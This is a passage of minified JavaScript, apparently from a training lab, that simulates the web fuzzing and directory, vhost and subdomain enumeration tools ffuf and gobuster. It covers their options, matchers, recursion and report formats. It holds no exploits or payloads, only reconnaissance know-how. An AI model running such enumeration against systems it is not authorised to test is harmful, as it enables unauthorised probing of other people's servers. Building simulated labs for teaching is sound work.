Ee=Pe(zo(e,ie));n.ic&&(Ee=Ee.filter(je=>!/^\s*#/.test(je)).map(je=>je.replace(/\s+#.*$/,""))),n.D&&p.length?Ee=Ee.flatMap(je=>je.includes("%EXT%")?p.map(Ke=>je.split("%EXT%").join(Ke.replace(/^\./,""))):[je]):p.length&&he==="FUZZ"&&(Ee=Ee.flatMap(je=>[je,...p.map(Ke=>je+Ke)])),h.push({key:he,abs:de,L:Ee})}i==="sniper"&&h.length>1&&o.push("sniper mode only supports one wordlist"),n.w||o.push("Either -w or --input-cmd flag is required");let S=n.fmode??"or",m=n.mmode??"or";["and","or"].includes(S)||o.push(`Unrecognized value for parameter fmode: ${S}, valid values are: and, or`),["and","or"].includes(m)||o.push(`Unrecognized value for parameter mmode: ${m}, valid values are: and, or`);let P=[],O=[],y=(k,ee,ie)=>{if(ie===void 0)return;let he=wr(ee,ie);he.error?o.push(he.error):k.push(he)};y(P,"status",n.mc??(["ms","ml","mr","mt","mw"].some(k=>n[k]!==void 0)?void 0:Gi)),y(P,"line",n.ml),y(P,"regexp",n.mr),y(P,"size",n.ms),y(P,"time",n.mt),y(P,"word",n.mw),y(O,"status",n.fc),y(O,"line",n.fl),y(O,"regexp",n.fr),y(O,"size",n.fs),y(O,"time",n.ft),y(O,"word",n.fw);let C=null;if(n.p!==void 0){let k=n.p.split("-").map(Number);k.length>2||k.some(ee=>!Number.isFinite(ee)||ee<0)?o.push('Delay needs to be either a single float: "0.1" or a range of floats, delimited by dash: "0.1-0.8"'):C=k}for(let k of["x","replay-proxy"])n[k]!==void 0&&!/^(https?|socks5h?):\/\/[^/]+/.test(n[k])&&o.push(k==="x"?"Bad proxy url (-x) format. Expected http, https or socks5 url":"Bad replay-proxy url (-replay-proxy) format. Expected http, https or socks5 url");/^socks/.test(n.x??"")&&o.push("A SOCKS proxy is not simulated here. Use -x http://127.0.0.1:8118");let N=n.of??"json";n.o&&!["all","json","ejson","html","md","csv","ecsv"].includes(N)&&o.push(`Unknown output file format (-of): ${N}`),u.data&&u.method==="GET"&&!n.request&&(u.method="POST");let Z=()=>[u.url,u.method,u.data,...u.headers.flat()],_={};for(let k of n.enc??[]){let[ee,ie=""]=k.split(":");_[ee]=ie.trim().split(/\s+/).map(he=>br[he]??(o.push(`Encoder ${he} is not simulated here. Known: ${Object.keys(br).join(", ")}`),de=>de))}let x=h;if(i==="sniper"?(Z().some(k=>k.includes("FUZZ"))&&o.push("FUZZ keyword defined, but we are using sniper mode."),n.w&&Z().join("").split("§").length<3&&o.push("Template § defined, but not found in pairs in headers, method, URL or POST data.")):x=h.filter(k=>{let ee=Z().some(ie=>ie.includes(k.key));return ee||e.err(`Keyword ${k.key} defined, but not found in headers, method, URL or POST data.
`),ee}),n.recursion&&!u.url.endsWith("FUZZ")&&o.push("When using -recursion the URL (-u) must end with FUZZ keyword."),n.json&&n.v&&o.push("Cannot have -json and -v"),n["recursion-strategy"]&&!["default","greedy"].includes(n["recursion-strategy"])&&o.push(`Unrecognized value for parameter recursion-strategy: ${n["recursion-strategy"]}, valid values are: default, greedy`),o.length)return e.err(`${Kn}
Encountered error(s): ${o.length} errors occured.
${o.map(k=>`	* ${k}
`).join("")}
`),1;let U=!!n.s,X=n.t??40,Y=!!(n.ac||n.acc||n.acs||n.ach),H=x.map(k=>k.key).sort(),F=(k,ee)=>` :: ${k.padEnd(16)} : ${ee}
`,V=new Pt(e),ne=k=>{V.clear(),e.out(k)},J=(k,ee)=>n.c?`[${ee}${k}${He.r}]`:`[${k}]`,ce=(k,ee="INFO",ie=He.blu)=>{if(U){ee!=="INFO"&&e.err(k+`
`);return}V.clear(),e.err(`${J(ee,ie)} ${k}
${ee==="INFO"?`
`:""}`)};U||e.err(`
       ${Bo("ffuf")}
       2.1.0-dev
${"_".repeat(48)}

${F("Method",u.method)}${F("URL",u.url)}${x.map(k=>F("Wordlist",`${k.key}: ${k.abs}`)).join("")}${u.headers.map(([k,ee])=>F("Header",`${k}: ${ee}`)).join("")}${u.data?F("Data",u.data):""}${p.length?F("Extensions",p.join(" ")+" "):""}${n.o?F("Output file",n.o+(N==="all"?".{json,ejson,html,md,csv,ecsv}":""))+F("File format",N):""}${F("Follow redirects",!!n.r)}${F("Calibration",Y)}${n.x?F("Proxy",n.x):""}${n["replay-proxy"]?F("ReplayProxy",n["replay-proxy"]):""}${F("Timeout",n.timeout??10)}${F("Threads",X)}${C?F("Delay",C.length>1?`${C[0].toFixed(2)} - ${C[1].toFixed(2)} seconds`:`${C[0].toFixed(2)} seconds`):""}${P.map(k=>F("Matcher",`${$r[k.kind]}: ${k.v}`)).join("")}${O.map(k=>F("Filter",`${$r[k.kind]}: ${k.v}`)).join("")}${"_".repeat(48)}

`);let Q=ut(u.url+e.sh.now()),c=new Ye(e,{via:"ffuf",ua:"Fuzz Faster U Fool v2.1.0-dev",proxy:n.x,insecure:!0,timeout:n.timeout??10,threads:X,rate:n.rate??0,delay:C?()=>1e3*(C.length>1?C[0]+Q()*(C[1]-C[0]):C[0]):0}),v=n["replay-proxy"]?new Ye(e,{via:"ffuf",ua:"Fuzz Faster U Fool v2.1.0-dev",proxy:n["replay-proxy"],insecure:!0}):null,E=[],I=0,b=0,$=0,w=null,A=0,j=[],D=mt(e.args.join(" ")).slice(0,5);if(i==="sniper"){let ee=Z().reduce((ie,he)=>ie+(he.split("§").length-1)/2,0);for(let ie=0;ie<Math.floor(ee);ie++){let he=-1,de=vt=>vt.split("§").map((cn,Es)=>Es%2&&++he===ie?"FUZZ":cn).join(""),Ue=de(u.url),Ee=de(u.method),je=de(u.data),Ke=u.headers.map(([vt,bt])=>[de(vt),de(bt)]);j.push({url:Ue,method:Ee,data:je,headers:Ke,depth:0,shown:u.url})}}else j.push({...u,depth:0});let ue=i==="sniper"?["FUZZ"]:H,re=x.length?i==="pitchfork"?Math.max(...x.map(k=>k.L.length)):x.reduce((k,ee)=>k*ee.L.length,1):1,G=k=>{let ee={};if(i==="pitchfork")for(let ie of x){if(k>=ie.L.length)return null;ee[ie.key]=ie.L[k]}else for(let ie of x)ee[ie.key]=ie.L[k%ie.L.length],k=Math.floor(k/ie.L.length);for(let ie of Object.keys(ee))for(let he of _[ie]??[])ee[ie]=he(ee[ie]);return ee};i==="pitchfork"&&x.length?b=Math.min(...x.map(k=>k.L.length)):b=re;let te=(k,ee)=>{let ie=he=>{for(let de of Object.keys(ee))he=he.split(de).join(ee[de]);return he};return{url:ie(k.url),method:ie(k.method),body:ie(k.data),headers:k.headers.map(([he,de])=>[ie(he),ie(de)]),http2:n.http2,sni:n.sni,rawPath:n.raw}},L=async(k,ee,ie=c)=>{let he=te(k,ee);if(/%(?![0-9a-fA-F]{2})/.test(he.url)&&!n.raw)return c.errors++,await c.tick(0),null;let de=n.r?await ie.follow(he):await ie.send(he);if(!de.ok)return null;let Ue=n["ignore-body"]?"":de.body,Ee={x:de,q:he,input:ee,status:de.status,size:n["ignore-body"]?+(de.headers.get("content-length")??0):Ue.length,words:Ue.split(" ").length,lines:Ue.split(`
`).length,ms:Math.round(de.ms),type:de.headers.get("content-type")??"",loc:de.status>=300&&de.status<400?de.headers.get("location")??"":"",url:he.url,get text(){return Nt(Ue)},head:""};return Ee.head=[...de.headers].map(([je,Ke])=>`${je}: ${Ke}
`).join(""),Ee},K=(k,ee,ie)=>ee==="and"?k.length>0&&k.every(he=>he.test(ie)):k.some(he=>he.test(ie)),d=[],T=k=>K(P,m,k)&&!K([...O,...d],S,k),a=()=>{if(U)return;let k=c.elapsed,[ee,ie,he]=bn(k);V.show(`:: Progress: [${I}/${b}] :: Job [${r+1}/${j.length}] :: ${k<1e3?0:Math.round(Math.min(c.n*1e3/k,99999))} req/sec :: Duration: [${ee}:${Ot(ie)}:${Ot(he)}] :: Errors: ${c.errors} ::`)},r=0;c.onTick=a;let l=k=>n.c?k<300?He.grn:k<400?He.blu:k<500?He.yel:He.red:"",f=n.c?He.r:"",g=(k,ee)=>{let ie=ue.length>1?ue.map(de=>`${de} : ${k.input[de]} `).join(""):k.input[ue[0]]??"";if(n.od){let de=`${k.x.sent}
---- ↑ Request ---- Response ↓ ----

${k.x.raw}`;k.file=mt(de),It(e,n.od),Ie(e,`${n.od}/${k.file}`,Nt(de))}if(n.json){ne(JSON.stringify(z(k,ee,!0))+`
`);return}if(U){ne(ie+`
`);return}let he=`[Status: ${k.status}, Size: ${k.size}, Words: ${k.words}, Lines: ${k.lines}, Duration: ${k.ms}ms]`;ue.length>1||n.v||n.od?ne(`${l(k.status)}${he}${f}
${n.v?`| URL | ${k.url}
${k.loc?`| --> | ${k.loc}
`:""}`:""}${k.file?`| RES | ${k.file}
`:""}${ue.map(de=>`    * ${de}: ${k.input[de]??""}
`).join("")}
`):ne(`${l(k.status)}${ie.padEnd(23)} ${he}${f}
`)},z=(k,ee,ie)=>{let he=de=>ie?it(ze(de)):de;return{input:{FFUFHASH:he(D+ee.toString(16)),...Object.fromEntries(ue.map(de=>[de,he(k.input[de]??"")]))},position:ee,status:k.status,length:k.size,words:k.words,lines:k.lines,"content-type":k.type,redirectlocation:k.loc,scraper:{},duration:Math.round(k.x.ms*1e6),resultfile:k.file??"",url:k.url,host:k.q.headers.find(([de])=>de==="Host")?.[1]??Oe(k.url)?.host??""}},W=async(k,ee)=>{let ie=n.ack??"FUZZ",he={...ee};if(!(ie in he)){ce(`Autocalibration keyword "${ie}" not found in the request.`,"ERR",He.red);return}let de=n.acc?[n.acc]:[];if(!n.acc)for(let Ue of n.acs??["basic"]){if(!["basic","advanced"].includes(Ue)){ce(`Skipping strategy "${Ue}" because of error: open /home/${e.who.name}/.config/ffuf/autocalibration/${Ue}.json: no such file or directory
`,"WARN",He.red);continue}de.push(["admin"+Q.str(16),"admin"+Q.str(8)],[".htaccess"+Q.str(16),".htaccess"+Q.str(8)],[Q.str(16),Q.str(8)]),Ue==="advanced"&&de.push(["admin"+Q.str(16)+"/","admin"+Q.str(8)+"/"],[Q.str(16)+"/",Q.str(8)+"/"])}for(let Ue of de){let Ee=[];for(let je of Ue){let Ke=await L(k,{...he,[ie]:je});Ke&&T(Ke)&&Ee.push(Ke)}if(Ee.length){for(let[je,Ke]of[["size","size"],["words","word"],["lines","line"]])if(Ee.every(vt=>vt[je]===Ee[0][je])){K([...O,...d],"or",Ee[0])||d.push(wr(Ke,String(Ee[0][je])));break}}}},le=null;try{for(r=0;r<j.length&&!w;r++){let k=j[r];I=0,A=c.elapsed,r&&ce(i==="sniper"?`Starting queued sniper job (${r+1} of ${j.length}) on target: ${k.shown}`:`Starting queued job on target: ${k.url}`);let ee=!Y;for(let ie=0;ie<re;ie++){let he=G(ie);if(!he)break;ee||(ee=!0,await W(k,he));let de=await L(k,he);if(I++,de&&(de.status===403&&$++,T(de)&&(de.x.keep(),g(de,ie+1),E.push([de,ie+1]),v&&await L(k,he,v),n.recursion))){let Ue=n["recursion-depth"]??0,Ee=n["recursion-strategy"]==="greedy",je=de.loc&&Ve(de.url,de.loc)===de.url+"/";(Ee||je)&&(Ue===0||k.depth<Ue?j.length<200&&(j.push({...u,url:de.url+"/FUZZ",depth:k.depth+1}),ce(`Adding a new job to the queue: ${de.url}/FUZZ`)):ce(Ee?`Maximum recursion depth reached. Ignoring: ${de.url}`:`Directory found, but recursion depth exceeded. Ignoring: ${de.url}/`,"WARN",He.red))}if(a(),(n.sf||n.sa)&&I>50&&$/I>.95&&(w="Getting an unusual amount of 403 responses, exiting."),(n.se||n.sa)&&c.errors>X*2&&(w="Receiving spurious errors, exiting."),n.maxtime&&c.elapsed>n.maxtime*1e3&&(w="Maximum running time for entire process reached, exiting."),n["maxtime-job"]&&c.elapsed-A>n["maxtime-job"]*1e3){ce("Maximum running time for this job reached, continuing with next job if one exists.","WARN",He.red);break}if(w)break}}}catch(k){if(!(k instanceof ht))throw k;le=k,w=`Caught keyboard interrupt (Ctrl-C)
`}if(w&&ce(w,"WARN",He.red),r=Math.min(r,j.length-1),n.o&&!(n.or&&!E.length)){let k=N==="all"?["json","ejson","html","md","csv","ecsv"]:[N];for(let ee of k)try{Ie(e,N==="all"?`${n.o}.${ee}`:n.o,ve(ee))}catch(ie){ce(`open ${n.o}: ${ie.message.toLowerCase()}`,"ERR",He.red)}}else n.o&&ce("No results and -or defined, output file not written.");if(U||(a(),V.end()),e.sh.note("ffuf",E.length),le)throw le;return 0;function ve(k){let ee=`ffuf ${e.args.join(" ")}`,ie=Ze("%Y-%m-%dT%H:%M:%S%:z",e.sh.now()),he=E.map(([Ee,je])=>z(Ee,je,k==="ejson")),de=Ee=>[...ue.map(je=>Ee.input[je]),Ee.url,Ee.redirectlocation,Ee.position,Ee.status,Ee.length,Ee.words,Ee.lines,Ee["content-type"],`${(Ee.duration/1e6).toFixed(0)}ms`,Ee.resultfile,Ee.input.FFUFHASH];if(k==="json"||k==="ejson")return JSON.stringify({commandline:ee,time:ie,results:he,config:{autocalibration:Y,autocalibration_keyword:n.ack??"FUZZ",cmdline:ee,postdata:u.data,extensions:p,fmode:S,follow_redirects:!!n.r,headers:Object.fromEntries(u.headers),inputmode:i,method:u.method,outputfile:n.o,outputformat:N,proxyurl:n.x??"",rate:n.rate??0,recursion:!!n.recursion,recursion_depth:n["recursion-depth"]??0,threads:X,timeout:n.timeout??10,url:u.url}});if(k==="csv"||k==="ecsv"){let Ee=je=>(je=String(je),/[",\n]/.test(je)?`"${je.replace(/"/g,'""')}"`:je);return[[...ue,"url","redirectlocation","position","status_code","content_length","content_words","content_lines","content_type","duration","resultfile","Ffufhash"],...he.map(je=>{let Ke=de(je);return k==="ecsv"&&ue.forEach((vt,bt)=>{Ke[bt]=it(ze(je.input[vt]))}),Ke})].map(je=>je.map(Ee).join(",")).join(`
`)+`
`}if(k==="md")return`# FFUF Report

  Command line : \`${ee}\`
  Time: ${ie}

  | ${ue.join(" | ")} | URL | Redirectlocation | Position | Status Code | Content Length | Content Words | Content Lines | Content Type | Duration | ResultFile | ScraperData | Ffufhash
  | ${ue.map(()=>":-").join(" | ")} | :-- | :--------------- | :---- | :------- | :---------- | :------------- | :------------ | :--------- | :----------- | :------------ | :-------- |
${he.map(Ee=>{let je=de(Ee);return`  | ${[...je.slice(0,-1),"",je.at(-1)].join(" | ")}
`}).join("")}`;let Ue=Ee=>String(Ee).replace(/[&<>"]/g,je=>`&#${je.charCodeAt(0)};`);return`<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>FFUF Report</title></head>
<body>
<h1>FFUF Report</h1>
<pre>${Ue(ee)}</pre>
<pre>${Ue(ie)}</pre>
<table>
<tr><th>${[...ue,"URL","Redirect location","Position","Status","Length","Words","Lines","Type","Duration","Resultfile"].join("</th><th>")}</th></tr>
${he.map(Ee=>`<tr><td>${de(Ee).slice(0,-1).map(Ue).join("</td><td>")}</td></tr>`).join(`
`)}
</table>
</body>
</html>
`}}var js="=".repeat(63)+`
`,Qs="3.8.2",Yn=[["url","u","str","The target URL"],["cookies","c","str","Cookies to use for the requests"],["username","U","str","Username for Basic Auth"],["password","P","str","Password for Basic Auth"],["follow-redirect","r","bool","Follow redirects (default: false)"],["headers","H","many","Specify HTTP headers, -H 'Header1: val1' -H 'Header2: val2'"],["no-canonicalize-headers","nch","bool","Send header names as they are (default: false)"],["method","m","str",'the HTTP method (default: "GET")'],["useragent","a","str",`Set the User-Agent string (default: "gobuster/${Qs}")`],["random-agent","rua","bool","Use a random User-Agent string (default: false)"],["proxy","","str","Proxy to use for requests [http(s)://host:port]"],["timeout","to","dur","HTTP Timeout (default: 10s)"],["no-tls-validation","k","bool","Skip TLS certificate verification (default: false)"],["retry","","bool","Should retry on request timeout (default: false)"],["retry-attempts","ra","int","Times to retry on request timeout (default: 3)"]],xn=[["wordlist","w","str","Path to the wordlist. Set to - to use STDIN."],["delay","d","dur","Time each thread waits between requests (e.g. 1500ms) (default: 0s)"],["threads","t","int","Number of concurrent threads (default: 10)"],["wordlist-offset","wo","int","Resume from a given position in the wordlist (default: 0)"],["output","o","str","Output file to write results to (defaults to stdout)"],["quiet","q","bool","Don't print the banner and other noise (default: false)"],["no-progress","np","bool","Don't display progress (default: false)"],["no-error","ne","bool","Don't display errors (default: false)"],["pattern","p","str","File containing replacement patterns"],["no-color","nc","bool","Disable color output (default: false)"],["debug","","bool","enable debug output (default: false)"]],En=["help","h","bool","show help"],Is={dir:["Uses directory/file enumeration mode",[...Yn,...xn,["status-codes","s","str","Positive status codes (will be overwritten with status-codes-blacklist if set). Can also handle ranges like 200,300-400,404"],["status-codes-blacklist","b","str",'Negative status codes (will override status-codes if set). Can also handle ranges like 200,300-400,404. (default: "404")'],["extensions","x","str","File extension(s) to search for"],["extensions-file","X","str","Read file extension(s) to search from the file"],["expanded","e","bool","Expanded mode, print full URLs (default: false)"],["no-status","n","bool","Don't print status codes (default: false)"],["hide-length","hl","bool","Hide the length of the body in the output (default: false)"],["add-slash","f","bool","Append / to each request (default: false)"],["discover-backup","db","bool","Upon finding a file search for backup files by appending multiple backup extensions (default: false)"],["exclude-length","xl","str","exclude the following content lengths (completely ignores the status). Commas and ranges like 203-206 work"],["force","","bool","Continue even if the prechecks fail (default: false)"],En]],vhost:["Uses VHOST enumeration mode (you most probably want to use the IP address as the URL parameter)",[...Yn,...xn,["append-domain","ad","bool","Append main domain from URL to words from wordlist. Otherwise the fully qualified domains need to be specified in the wordlist. (default: false)"],["exclude-length","xl","str","exclude the following content lengths. Commas and ranges like 203-206 work"],["exclude-status","xs","str","exclude the following status codes. Can also handle ranges like 200,300-400,404."],["domain","do","str","the domain to append when using an IP address as URL"],["force","","bool","Force execution even when result is not guaranteed. (default: false)"],["exclude-hostname-length","xh","bool","Automatically adjust exclude-length based on dynamic hostname length in responses (default: false)"],En]],dns:["Uses DNS subdomain enumeration mode",[["domain","do","str","The target domain"],["check-cname","c","bool","Also check CNAME records (default: false)"],["timeout","to","dur","DNS resolver timeout (default: 1s)"],["wildcard","wc","bool","Force continued operation when wildcard found (default: false)"],["no-fqdn","nf","bool","Do not automatically add a trailing dot to the domain (default: false)"],["resolver","","str","Use custom DNS server (format server.com or server.com:port)"],...xn,En]],fuzz:["Uses fuzzing mode. Replaces the keyword FUZZ in the URL, Headers and the request body",[...Yn,...xn,["exclude-statuscodes","b","str","Excluded status codes. Can also handle ranges like 200,300-400,404."],["exclude-length","xl","str","exclude the following content lengths (completely ignores the status). Commas and ranges like 203-206 work"],["body","B","str","Request body"],En]]},eo=e=>{let t=Is[e][1].map(([n,o,u,i])=>{let h=u==="bool"?"":" value",q=o?`, ${o.length>1?"--":"-"}${o}${h}`:"";return[u==="many"?`--${n}${h}${q} [ --${n}${h}${q} ]`:`--${n}${h}${q}`,i]}),s=Math.max(...t.map(n=>n[0].length))+2;return`NAME:
   gobuster ${e} - ${Is[e][0]}

USAGE:
   gobuster ${e} [command options]

OPTIONS:
${t.map(([n,o])=>`   ${n.padEnd(s)}${o}`).join(`
`)}
`},Sr=`NAME:
   gobuster - find folders, files, virtual hosts and subdomains

USAGE:
   gobuster command [command options]

VERSION:
   ${Qs}

COMMANDS:
${Object.entries(Is).map(([e,t])=>`   ${e.padEnd(8)} ${t[0]}`).join(`
`)}
   help, h  Shows a list of commands or help for one command

Not simulated in this lab: tftp, s3, gcs

GLOBAL OPTIONS:
   --help, -h     show help
   --version, -v  print the version
`,pt=(e,t,s="")=>{throw new ye(s+yn(e,t).trimEnd(),1)};async function vr(e){let[t,...s]=e.args;if(!t||/^(help|h|--?help|-h)$/.test(t))return e.out(Is[s[0]]?eo(s[0]):Sr),0;if(/^(--?version|-v)$/.test(t))return e.out(`gobuster version ${Qs}
`),0;if(["tftp","s3","gcs"].includes(t))throw new ye(`gobuster: the mode ${t} is not simulated here. Try dir, vhost, dns or fuzz.`,1);if(!Is[t])return e.err(t[0]==="-"?`Incorrect Usage: flag provided but not defined: ${t}

${Sr}`:`No help topic for '${t}'
`),t[0]==="-"?1:3;let n={},o={};for(let[d,T,a]of Is[t][1])n[d]=a,o[d]=d,T&&(n[T]=a,o[T]=d);let u;try{u=Ct(s,n,{code:1})}catch(d){throw d instanceof ye&&(t==="dns"&&/for flag -d:/.test(d.message)&&(d.message+=" (-d is the delay since version 3.7. The domain is --domain or --do)"),pt(e,d.message,`Incorrect Usage: ${d.message}

${eo(t)}`)),d}let i={};for(let[d,T]of Object.entries(u.o))i[o[d]]=o[d]in i&&Array.isArray(T)?[...i[o[d]],...T]:T;if(i.help)return e.out(eo(t)),0;let q=[t==="dns"?"domain":"url","wordlist"].filter(d=>i[d]===void 0);if(q.length&&pt(e,q.length>1?`Required flags "${q.join(", ")}" not set`:`Required flag "${q[0]}" not set`),i.wordlist!=="-"){let d=tt(e,i.wordlist);d&&pt(e,/no such/.test(d)?`wordlist file "${i.wordlist}" does not exist: stat ${i.wordlist}: ${d}`:`failed to open wordlist: open ${i.wordlist}: ${d}`)}let p=Pe(xe(e,i.wordlist)??"").filter(d=>d.trim()!==""&&!/^#/.test(d)).map(d=>d.trim());i["wordlist-offset"]&&(i["wordlist-offset"]>p.length&&pt(e,"offset is greater than the number of lines in the wordlist"),p=p.slice(i["wordlist-offset"]));let S=[];if(i.pattern){let d=xe(e,i.pattern);d===null&&pt(e,`could not open pattern file ${JSON.stringify(i.pattern)}: open ${i.pattern}: ${tt(e,i.pattern)}`),S=Pe(d).map(T=>T.trim()).filter(Boolean),p=p.flatMap(T=>[T,...S.map(a=>a.split("{GOBUSTER}").join(T))])}let m=i.threads??10;m<1&&pt(e,"threads must be bigger than 0");let P=e.tty&&!i["no-color"]?He:{r:"",red:"",grn:"",yel:"",blu:"",cyn:""},O=new Pt(e),y=!i.quiet&&!i["no-progress"],C=[],N=d=>{O.clear(),e.out(d),C.push(d.replace(/\x1b\[[\d;]*m/g,""))},Z=(d,T)=>{O.clear(),e.err(`[${d}] ${T}
`)},_=(d,T)=>{if(i.quiet)return;let a=Math.max(...d.map(r=>r[0].length))+4;e.err(`${js}Gobuster v${Qs}
${js}${d.map(([r,l])=>`[+] ${(r+":").padEnd(a)}${l}
`).join("")}${js}Starting gobuster in ${T} mode
${js}`)},x=p.length,U=0,X=()=>{y&&O.show(`Progress: ${U} / ${x} (${x?(U*100/x).toFixed(2):"0.00"}%)`)},Y=()=>{if(y&&(X(),O.end()),i.quiet||e.err(`${js}Finished
${js}`),i.output)try{Ie(e,i.output,C.join(""))}catch(d){pt(e,`error on creating output file: open ${i.output}: ${d.message.toLowerCase()}`)}e.sh.note("gobuster",C.length)},H=d=>{throw d instanceof ht&&(O.clear(),i.quiet||e.err(`[!] Keyboard interrupt detected, terminating.
`),Y()),d},F=d=>d===0?"0s":d<1e3?`${d}ms`:d<6e4?`${d/1e3}s`:`${Math.floor(d/6e4)}m${d%6e4/1e3}s`,V=S.length?[["Patterns",`${i.pattern} (${S.length} entries)`]]:[],ne=ut(e.sh.now()+p.length);if(t==="dns"){let d=i.domain.replace(/\.$/,""),T=ns(e,`${Qt(ne)}.${d}`),a=T?.a.join(",");_([["Domain",d],["Threads",m],...i.delay?[["Delay",F(i.delay)]]:[],...i.resolver?[["Resolver",i.resolver]]:[],...i["check-cname"]?[["Check CNAME","true"]]:[],...i.wildcard?[["Wildcard forced","true"]]:[],["Timeout",F(i.timeout??1e3)],["Wordlist",i.wordlist],...V],"DNS enumeration"),T&&!i.wildcard&&pt(e,`error on running gobuster on ${d}: the DNS Server returned the same IP for every domain. IP address(es) returned: ${a}. To force processing of Wildcard DNS, specify the '--wildcard' switch`),ns(e,d)||Z("INFO",`[-] Unable to validate base domain: ${d} (lookup ${d}. on 127.0.0.53:53: no such host)`);try{for(let r of p){U++,U%20===0&&await e.wait(e.term?.erase?30:0);let l=`${r}.${d}`;if(!/^[a-z0-9_.*-]+$/i.test(l)){X();continue}let f=ns(e,l);f&&f.a.length&&f.a.join(",")!==a&&N(`${l} ${P.grn}${f.a.join(",")}${P.r}${i["check-cname"]&&f.cname?`${P.grn} CNAME: ${f.cname}${P.r}`:""}
`),X()}}catch(r){H(r)}return e.sh.note("gobuster-dns",d),Y(),0}t==="fuzz"&&![i.url,i.body??"",...i.headers??[],i.username??"",i.password??""].some(d=>d.includes("FUZZ"))&&pt(e,"please provide the FUZZ keyword");let J=/^https?:\/\//i.test(i.url)?i.url:/^[a-z]+:\/\//i.test(i.url)?pt(e,"url scheme not supported"):"http://"+i.url,ce=Oe(J);ce||pt(e,`url ${i.url} is not valid`),t==="dir"?J=`${ce.scheme}://${ce.user?ce.user+"@":""}${ce.host}${ce.path.replace(/\/?$/,"/")}`:ce.target==="/"&&!J.endsWith("/")&&(J+="/");let Q=t==="dir"?J.replace(/\/$/,""):J.replace(/^(https?:\/\/[^/]+)\/$/,"$1"),c=[];for(let d of i.headers??[]){let T=d.indexOf(":");T<1&&pt(e,`invalid header format for header "${d}"`),c.push([d.slice(0,T).trim(),d.slice(T+1).trim()])}i.cookies&&c.push(["Cookie",i.cookies]),(i.username!==void 0||i.password!==void 0)&&((!i.username||i.password===void 0)&&pt(e,"username was provided but password is missing"),t!=="fuzz"&&c.push(["Authorization","Basic "+it(ze(`${i.username}:${i.password}`))]));let v=(d,T="")=>{let a=Vs(i[d]??T);return a||pt(e,`invalid value for ${d}: invalid string given: ${i[d]}`),a},E=v("exclude-length"),I,b;t==="dir"&&(i["status-codes"]&&i["status-codes-blacklist"]===void 0&&pt(e,`status-codes ("${i["status-codes"]}") and status-codes-blacklist ("404") are both set - please set only one. status-codes-blacklist is set by default so you might want to disable it by supplying an empty string`),b=v("status-codes-blacklist","404"),I=v("status-codes"),!b.empty&&!I.empty&&pt(e,`status-codes ("${i["status-codes"]}") and status-codes-blacklist ("${i["status-codes-blacklist"]}") are both set - please set only one. status-codes-blacklist is set by default so you might want to disable it by supplying an empty string`),b.empty&&I.empty&&pt(e,"status-codes and status-codes-blacklist are both not set, please set one")),i.proxy&&!/^https?:\/\/./.test(i.proxy)&&pt(e,`proxy URL is invalid (parse "${i.proxy}": first path segment in URL cannot contain colon)`);let $=(i.extensions??"").split(",").map(d=>d.trim().replace(/^\./,"")).filter(Boolean);if(i["extensions-file"]){let d=xe(e,i["extensions-file"]);d===null&&pt(e,`invalid value for extensions file: open ${i["extensions-file"]}: ${tt(e,i["extensions-file"])}`),$.push(...Pe(d).map(T=>T.trim().replace(/^\./,"")).filter(Boolean))}$=[...new Set($)];let w=t==="vhost"?v("exclude-status"):t==="fuzz"?v("exclude-statuscodes"):null,A=i["random-agent"]?"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36":i.useragent??`gobuster/${Qs}`,j=i.domain??ce.hostname;_([["Url",Q],["Method",i.method??"GET"],["Threads",m],...i.delay?[["Delay",F(i.delay)]]:[],["Wordlist",i.wordlist],...V,...t==="dir"?b.empty?[["Status codes",i["status-codes"]]]:[["Negative Status codes",i["status-codes-blacklist"]??"404"]]:t==="fuzz"&&!w.empty?[["Excluded Status codes",i["exclude-statuscodes"]]]:[],...E.empty||t==="vhost"?[]:[["Exclude Length",i["exclude-length"]]],...i.proxy?[["Proxy",i.proxy]]:[],...i.cookies?[["Cookies",i.cookies]]:[],["User Agent",A],...i["hide-length"]?[["Show length","false"]]:[],...i.username?[["Auth User",i.username]]:[],...$.length?[["Extensions",$.join(",")]]:[],...i["add-slash"]?[["Add Slash","true"]]:[],...i["follow-redirect"]?[["Follow Redirect","true"]]:[],...i.expanded?[["Expanded","true"]]:[],...i["no-status"]?[["No status","true"]]:[],["Timeout",F(i.timeout??1e4)],...t==="vhost"?[["Append Domain",!!i["append-domain"]],...E.empty?[]:[["Exclude Length",i["exclude-length"]]],["Exclude Hostname Length",!!i["exclude-hostname-length"]]]:[]],{dir:"directory enumeration",vhost:"VHOST enumeration",fuzz:"fuzzing"}[t]);let D=new Ye(e,{via:"gobuster",ua:A,proxy:i.proxy,insecure:!!i["no-tls-validation"],timeout:(i.timeout??1e4)/1e3,threads:m,delay:i.delay??0,extra:t==="fuzz"?[]:c}),ue=(d,T)=>(d.error.code==="refused"?"connection refused":d.error.code==="timeout"?"timeout occurred during the request":null)??`unable to connect to ${T}: ${Js(i.method??"GET",T,d)}`,re=async(d,T={})=>{let a={method:i.method??"GET",url:d,body:i.body,...T},r,l=i.retry?(i["retry-attempts"]??3)+1:1;do r=i["follow-redirect"]?await D.follow(a):await D.send(a);while(r.error?.code==="timeout"&&--l>0);return r},G=(d,T)=>{i["no-error"]||Z("ERROR",d.error.code==="timeout"?"timeout occurred during the request":d.error.code==="refused"?"connection refused":Js(i.method??"GET",T,d))},te=(d,T)=>d.padEnd(T),L=d=>d===200?P.grn:d<400&&d>=300?P.cyn:d>=500?P.red:d>=400?P.yel:"",K=d=>d.headers.get("location")?`${P.blu} [--> ${d.headers.get("location")}]${P.r}`:"";try{if(t==="dir"){let d=await re(J);d.ok||(O.clear(),pt(e,`error on running gobuster on ${J}: ${ue(d,J)}`));let T=l=>(b.empty?I(l.status):!b(l.status))&&!E(l.body.length),a=`${J}${Qt(ne)}${i["add-slash"]?"/":""}`;d=await re(a),d.ok&&T(d)&&!i.force&&pt(e,`error on running gobuster on ${J}: the server returns a status code that matches the provided options for non existing urls. ${a} => ${d.status}${d.headers.get("location")?` (redirect to ${d.headers.get("location")})`:""} (Length: ${d.body.length}). Please exclude the response length or the status code or set the wildcard option.. To continue please exclude the status code or the length`),x=p.length*(1+$.length);let r=async l=>{let f=l.replace(/^\/+/,"")+(i["add-slash"]&&!l.endsWith("/")?"/":""),g=J+f,z=await re(g);if(U++,!z.ok)return G(z,g),X(),!1;let W=T(z);return W&&(z.keep(),N(`${te(i.expanded?Q+"/"+f:f,20)}${i["no-status"]?"":`${L(z.status)} 